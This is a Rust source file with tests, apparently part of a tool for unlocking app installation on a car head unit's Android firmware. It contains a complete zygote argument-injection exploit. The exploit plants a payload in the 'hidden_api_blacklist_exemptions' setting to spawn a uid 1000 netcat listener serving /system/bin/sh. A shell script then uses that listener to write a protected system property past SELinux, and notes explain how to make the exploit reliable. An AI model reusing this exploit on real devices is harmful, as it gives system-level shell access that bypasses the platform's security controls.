//! Unlocking the firmware's installer: the payload string, the script that
//! plants it, and the two settings that say whether it worked.
//!
//! The firmware refuses `adb install` and `pm install` with `not support adb
//! install <package>`: a custom package manager reads three values at its own
//! startup — the ADB whitelist (`ro.config.adb_install_package`), the list of
//! allowed installers (`ro.config.default_app_installer`) and
//! `sys.config.app_install_disabled`. Setting that last property to `false`
//! switches both checks off, but the property belongs to the system context,
//! so an ordinary ADB shell (uid 2000, `u:r:shell:s0`) is refused by SELinux.
//!
//! The way in is the setting the firmware itself carries,
//! `hidden_api_blacklist_exemptions`: the system server hands its value to
//! zygote, and zygote reads the argument list that follows it. Planting a
//! payload there raises a separate process as uid 1000
//! (`u:r:system_app:s0`) listening on a local port — a shell that may write
//! system properties. Nothing about the payload replaces the application that
//! triggered it, and nothing it runs outlives the head unit's next start.
//!
//! What this module fixes, from the recipe that proved itself on the car:
//!
//! - `--runtime-flags=2049`, the value the firmware's own tool uses. The
//!   larger flags used earlier in development desynchronised AMS from zygote
//!   and left the screen black after a restart.
//! - No `exec` of the triggered application. The payload only listens; the
//!   application zygote was asked for is started by itself.
//! - The cleanup happens inside the script, and is checked: the setting must
//!   read `null` afterwards, and is deleted a second time if it does not. A
//!   payload left armed in the setting is what zygote replays at every start,
//!   which is how a head unit once came up with a black screen and no ADB.
//!
//! The property is *not* restarted here. `ctl.restart zygote` applies it, and
//! also drops USB back to Host, so the operator decides when that happens.

/// What an unlock ended as.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Unlock {
    /// The property already read `false`: nothing was planted and nothing
    /// changed on the head unit.
    Ready,
    /// The property was set to `false` through the raised shell, and the
    /// setting was read back as `null`.
    Unlocked,
    /// The property did not change. The text is what the head unit said, which
    /// is the whole point: an unlock that failed has to name itself.
    Blocked(String),
}

impl std::fmt::Display for Unlock {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Ready => formatter.write_str("the installer checks were already off"),
            Self::Unlocked => formatter.write_str("the installer checks are off"),
            Self::Blocked(reason) => {
                write!(formatter, "the installer checks are still on: {reason}")
            }
        }
    }
}

/// The setting whose value zygote turns into an argument list.
pub const SETTING: &str = "hidden_api_blacklist_exemptions";

/// The property the package manager reads at its own startup.
pub const PROPERTY: &str = "sys.config.app_install_disabled";

/// The value of that property which switches the installer checks off.
pub const PROPERTY_OFF: &str = "false";

/// Where the raised system shell listens.
pub const PORT: &str = "4321";

/// The script uploaded for one unlock.
pub const SCRIPT: &str = "/data/local/tmp/ez6-inject.sh";

/// The payload: a listener as uid 1000, and nothing else.
///
/// The second line is the argument count the zygote reads next, and it counts
/// the options below it: `--runtime-args` through the `--invoke-with` command.
pub fn payload() -> String {
    [
        "LClass1;->method1(",
        "10",
        "--runtime-args",
        "--setuid=1000",
        "--setgid=1000",
        "--runtime-flags=2049",
        "--mount-external-full",
        "--setgroups=3003",
        "--nice-name=runnetcat",
        "--seinfo=platform:targetSdkVersion=30:complete",
        "--invoke-with",
        &format!("toybox nc -s 127.0.0.1 -p {PORT} -L /system/bin/sh -l;"),
    ]
    .join("\n")
}

/// The script that plants the payload, uses the shell it raises, and cleans up
/// behind itself.
///
/// It prints two lines the caller reads back — `prop=<value>` and
/// `setting=<value>` — so a script that ran is not mistaken for a script that
/// worked. Line endings are `\n`: the head unit's `sh` does not excuse `\r\n`.
pub fn script() -> String {
    format!(
        r#"#!/system/bin/sh
# Plant the firmware payload, raise its system shell, then leave nothing armed.
# Written by EZ-6 APK Setup; every line is idempotent, so a rerun is safe.
SETTINGS={setting}
PROPERTY={property}
OFF={off}
PORT={port}

settings put global "$SETTINGS" '{payload}'

# Zygote reads the setting when it starts a process, so start one. A head unit
# with nothing to launch answers an error here, which is not a failure.
monkey -p com.android.settings -c android.intent.category.LAUNCHER 1 >/dev/null 2>&1
sleep 2

# Through the raised shell: the property an ordinary shell may not write, then
# the same property read back. Both attempts carry `-w 10`, so a listener that
# never answers — the connection that does not go through — holds the script
# for ten seconds at most instead of forever, and the property read-back below
# reports it as the blocked unlock it is.
printf 'id\nsetprop %s %s\ngetprop %s\nexit\n' "$PROPERTY" "$OFF" "$PROPERTY" \
  | toybox nc -w 10 127.0.0.1 "$PORT" || toybox nc -w 10 127.0.0.1 "$PORT"
sleep 1

# Nothing is left armed: the setting is deleted, and deleted again when the
# read-back disagrees. This is the state a restart replays, so it is checked
# before the script says anything else.
settings delete global "$SETTINGS"
if [ "$(settings get global "$SETTINGS")" != "null" ]; then
  settings delete global "$SETTINGS"
  sleep 1
fi

# A blocked unlock has to name itself. When the property still reads on, the
# system shell never switched it — the listener never answered, or SELinux
# refused the write — and the log gets a reason instead of silence. The word
# "failed" is what the reader of this answer scans for.
if [ "$(getprop $PROPERTY)" != "$OFF" ]; then
  echo "note=the system shell on port $PORT failed to switch $PROPERTY to $OFF"
fi

echo "prop=$(getprop $PROPERTY)"
echo "setting=$(settings get global "$SETTINGS")"
"#,
        setting = SETTING,
        property = PROPERTY,
        off = PROPERTY_OFF,
        port = PORT,
        payload = payload(),
    )
}

/// One line of the script's answer, as `prop=<value>` or `setting=<value>`.
pub fn reported<'a>(output: &'a str, key: &str) -> Option<&'a str> {
    let prefix = format!("{key}=");
    output.lines().map(str::trim).find_map(|line| {
        line.strip_prefix(&prefix)
            .map(str::trim)
            .filter(|value| !value.is_empty())
    })
}

#[cfg(test)]
mod tests {
    #![expect(
        clippy::expect_used,
        reason = "a test reports a problem by panicking, and expect is the shortest way to say which assertion failed"
    )]
    use super::*;
    use anyhow::Result;

    /// The flags that once left the screen black are the ones this module must
    /// not grow again: they reach zygote with every application start, so a
    /// wrong value is a wrong value on every boot.
    #[test]
    fn the_payload_raises_a_listener_with_the_firmware_flags() {
        let payload = payload();
        assert!(payload.contains("--runtime-flags=2049"), "{payload}");
        assert!(!payload.contains("43267"), "{payload}");
        assert!(
            payload.contains(&format!("toybox nc -s 127.0.0.1 -p {PORT} -L")),
            "{payload}"
        );
        // The listener is a system process, which is the only reason for it.
        assert!(payload.contains("--setuid=1000"), "{payload}");
        assert!(payload.contains("--setgid=1000"), "{payload}");
    }

    /// A payload that runs the triggered application hands zygote a pid the
    /// activity manager never asked for. The listener is the whole job.
    #[test]
    fn the_payload_never_runs_the_application_it_triggered() {
        let payload = payload();
        for forbidden in ["exec", "boot.sh", "app_process", "ActivityThread"] {
            assert!(
                !payload.contains(forbidden),
                "the payload must not run {forbidden}: {payload}"
            );
        }
    }

    /// The argument count on the second line is what zygote reads next, so a
    /// new option in the payload has to be counted.
    #[test]
    fn the_payload_counts_its_own_arguments() -> Result<()> {
        let text = payload();
        let payload: Vec<&str> = text.lines().collect();
        let declared: usize = payload[1]
            .parse()
            .map_err(|error| anyhow::anyhow!("the argument count is not a number: {error}"))?;
        // The count includes the `--invoke-with` command itself.
        let options = payload.len() - 2;
        assert_eq!(
            declared, options,
            "the payload declares {declared} of {options}"
        );
        assert!(
            payload
                .last()
                .is_some_and(|line| line.starts_with("toybox nc")),
            "{text}"
        );
        Ok(())
    }

    /// A payload left armed is replayed by zygote at every start, which is how
    /// the head unit once came up without a screen. The script therefore
    /// deletes the setting, and deletes it again when the read-back disagrees.
    #[test]
    fn the_script_cleans_up_and_proves_the_cleanup() {
        let script = script();
        let plants = script.matches("settings put global \"$SETTINGS\"").count();
        let deletes = script
            .matches("settings delete global \"$SETTINGS\"")
            .count();
        assert_eq!(plants, 1, "the payload is planted once: {plants}");
        assert!(
            deletes >= 2,
            "the setting is deleted and rechecked: {deletes}"
        );
        assert!(
            script.contains(r#"if [ "$(settings get global "$SETTINGS")" != "null" ]; then"#),
            "the cleanup is verified against the setting itself"
        );
        // Both answers the caller reads back are printed.
        assert!(
            script.contains(r#"echo "prop=$(getprop $PROPERTY)""#),
            "{script}"
        );
        assert!(script.contains(r#"echo "setting=$(settings get global "$SETTINGS")""#));
    }

    /// A blocked unlock names itself: when the property still reads on, the
    /// script says the system shell failed to switch it, and the word "failed"
    /// is what the reader of the answer scans for. The note is printed only in
    /// that case, so a successful unlock stays silent.
    #[test]
    fn a_blocked_unlock_names_the_shell_that_did_not_answer() {
        let script = script();
        assert!(
            script.contains(
                r#"if [ "$(getprop $PROPERTY)" != "$OFF" ]; then"#
            ),
            "the note is guarded by the property still reading on: {script}"
        );
        assert!(
            script.contains("failed to switch $PROPERTY to $OFF"),
            "the note carries the word the reader scans for: {script}"
        );
        // The note precedes the verdict lines, so it is part of the answer.
        let note = script
            .find("note=the system shell")
            .expect("the note line is present");
        let verdict = script
            .find(r#"echo "prop="#)
            .expect("the verdict line is present");
        assert!(note < verdict, "the note is printed before the verdict");
    }

    /// The property is applied by restarting the framework, which drops USB.
    /// That decision belongs to the operator, so the script does not take it.
    #[test]
    fn the_script_does_not_restart_the_head_unit() {
        let script = script();
        for forbidden in ["ctl.restart", "reboot", "sleep 30"] {
            assert!(
                !script.contains(forbidden),
                "the script must not restart the head unit with {forbidden}: {script}"
            );
        }
    }

    #[test]
    fn the_script_is_written_with_unix_line_endings() {
        assert!(
            !script().contains('\r'),
            "the head unit's sh reads \\r\\n badly"
        );
    }

    #[test]
    fn a_reported_value_is_read_back_from_the_scripts_answer() {
        let output = "uid=1000(system)\nprop=false\nsetting=null\n";
        assert_eq!(reported(output, "prop"), Some("false"));
        assert_eq!(reported(output, "setting"), Some("null"));
        assert_eq!(reported(output, "missing"), None);
        assert_eq!(reported("prop=\n", "prop"), None);
    }
}
